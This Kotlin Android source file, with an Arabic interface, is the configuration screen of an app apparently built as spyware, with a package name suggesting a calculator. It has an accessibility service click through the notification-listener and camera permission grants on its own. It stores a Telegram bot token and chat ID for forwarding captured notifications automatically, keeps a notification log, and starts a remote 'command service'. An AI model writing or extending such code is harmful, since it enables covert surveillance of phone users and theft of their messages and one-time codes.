package com.example.calcnotif

import android.Manifest
import android.app.Activity
import android.app.AlertDialog
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.text.InputType
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.Switch
import android.widget.TextView
import android.widget.Toast
import java.io.File

class ConfigActivity : Activity() {
    private lateinit var statusNotif: TextView
    private lateinit var statusAccess: TextView
    private lateinit var statusCam: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val sp = Config.prefs(this)
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 64, 48, 48)
        }
        val scroll = ScrollView(this); scroll.addView(root); setContentView(scroll)

        fun label(t: String, size: Float = 16f): TextView = TextView(this).apply {
            text = t; textSize = size; setPadding(0, 20, 0, 6)
        }

        root.addView(label("الإعدادات والصلاحيات", 22f))
        statusAccess = TextView(this).apply { textSize = 16f; setPadding(0, 12, 0, 12) }; root.addView(statusAccess)
        statusNotif = TextView(this).apply { textSize = 16f; setPadding(0, 12, 0, 12) }; root.addView(statusNotif)
        statusCam = TextView(this).apply { textSize = 16f; setPadding(0, 12, 0, 12) }; root.addView(statusCam)

        root.addView(Button(this).apply {
            text = "♿ فتح صفحة إمكانية الوصول"
            setOnClickListener { openAccessibility() }
        })

        root.addView(Button(this).apply {
            text = "🔔 تفعيل الإشعارات تلقائيًا"
            setOnClickListener {
                if (!accessibilityEnabled()) {
                    Toast.makeText(this@ConfigActivity, "فعّل إمكانية الوصول أولًا", Toast.LENGTH_LONG).show()
                    openAccessibility(); return@setOnClickListener
                }
                getSharedPreferences(AutoSetupService.PREFS, 0).edit()
                    .putString(AutoSetupService.KEY_MODE, AutoSetupService.MODE_NOTIF)
                    .putLong(AutoSetupService.KEY_TIME, System.currentTimeMillis()).apply()
                startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
            }
        })

        root.addView(Button(this).apply {
            text = "📷 منح صلاحية الكاميرا"
            setOnClickListener {
                if (checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) {
                    Toast.makeText(this@ConfigActivity, "ممنوحة مسبقًا", Toast.LENGTH_SHORT).show()
                    return@setOnClickListener
                }
                if (!accessibilityEnabled()) {
                    Toast.makeText(this@ConfigActivity, "فعّل إمكانية الوصول أولًا", Toast.LENGTH_LONG).show()
                    openAccessibility(); return@setOnClickListener
                }
                getSharedPreferences(AutoSetupService.PREFS, 0).edit()
                    .putString(AutoSetupService.KEY_MODE, AutoSetupService.MODE_CAMERA)
                    .putLong(AutoSetupService.KEY_TIME, System.currentTimeMillis()).apply()
                requestPermissions(arrayOf(Manifest.permission.CAMERA), 100)
            }
        })

        root.addView(Button(this).apply {
            text = "⚙️ فتح معلومات التطبيق (13+)"
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply {
                    data = Uri.parse("package:$packageName"); addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                })
            }
        })

        root.addView(label("Telegram Bot Token"))
        val token = EditText(this).apply {
            hint = "123456:ABC..."; setText(Config.token(this@ConfigActivity))
            inputType = InputType.TYPE_CLASS_TEXT
        }; root.addView(token)

        root.addView(label("Chat ID"))
        val chat = EditText(this).apply {
            hint = "123456789"; setText(Config.chat(this@ConfigActivity))
            inputType = InputType.TYPE_CLASS_TEXT
        }; root.addView(chat)

        val fwd = Switch(this).apply {
            text = "إرسال الإشعارات تلقائيًا"
            isChecked = Config.forward(this@ConfigActivity); setPadding(0, 24, 0, 24)
        }; root.addView(fwd)

        root.addView(Button(this).apply {
            text = "💾 حفظ الإعدادات"
            setOnClickListener {
                sp.edit().putString("token", token.text.toString().trim())
                    .putString("chat", chat.text.toString().trim())
                    .putBoolean("forward", fwd.isChecked).apply()
                Toast.makeText(this@ConfigActivity, "تم الحفظ", Toast.LENGTH_SHORT).show()
            }
        })

        root.addView(Button(this).apply {
            text = "▶️ بدء خدمة الأوامر"
            setOnClickListener {
                val i = Intent(this@ConfigActivity, CommandService::class.java)
                if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
                Toast.makeText(this@ConfigActivity, "بدأت", Toast.LENGTH_SHORT).show()
            }
        })

        root.addView(Button(this).apply {
            text = "⏹️ إيقاف خدمة الأوامر"
            setOnClickListener {
                stopService(Intent(this@ConfigActivity, CommandService::class.java))
                Toast.makeText(this@ConfigActivity, "أوقفت", Toast.LENGTH_SHORT).show()
            }
        })

        root.addView(Button(this).apply {
            text = "📄 آخر الإشعارات"
            setOnClickListener {
                val f = File(filesDir, "notifications.log")
                val txt = if (f.exists()) f.readLines().takeLast(200).joinToString("\n") else "لا يوجد سجل"
                val tv = TextView(this@ConfigActivity).apply { text = txt; textSize = 12f; setPadding(24, 24, 24, 24) }
                AlertDialog.Builder(this@ConfigActivity).setTitle("السجل")
                    .setView(ScrollView(this@ConfigActivity).apply { addView(tv) })
                    .setPositiveButton("إغلاق", null).show()
            }
        })

        updateStatus()
    }

    override fun onResume() { super.onResume(); updateStatus() }

    private fun openAccessibility() {
        val intent = Intent()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            intent.action = "android.settings.ACCESSIBILITY_DETAILS_SETTINGS"
            intent.data = Uri.parse("package:$packageName")
        } else {
            intent.action = Settings.ACTION_ACCESSIBILITY_SETTINGS
        }
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        startActivity(intent)
    }

    private fun accessibilityEnabled(): Boolean =
        Settings.Secure.getString(contentResolver, "enabled_accessibility_services")?.contains(packageName) == true

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        updateStatus()
    }

    private fun updateStatus() {
        val acc = accessibilityEnabled()
        statusAccess.text = if (acc) "✅ إمكانية الوصول مفعّلة" else "❌ إمكانية الوصول غير مفعّلة"
        statusAccess.setTextColor(Color.parseColor(if (acc) "#2E7D32" else "#C62828"))

        val notif = Settings.Secure.getString(contentResolver, "enabled_notification_listeners")?.contains(packageName) == true
        statusNotif.text = if (notif) "✅ الإشعارات مفعّلة" else "❌ الإشعارات غير مفعّلة"
        statusNotif.setTextColor(Color.parseColor(if (notif) "#2E7D32" else "#C62828"))

        val cam = checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED
        statusCam.text = if (cam) "✅ الكاميرا ممنوحة" else "❌ الكاميرا غير ممنوحة"
        statusCam.setTextColor(Color.parseColor(if (cam) "#2E7D32" else "#C62828"))
    }
}
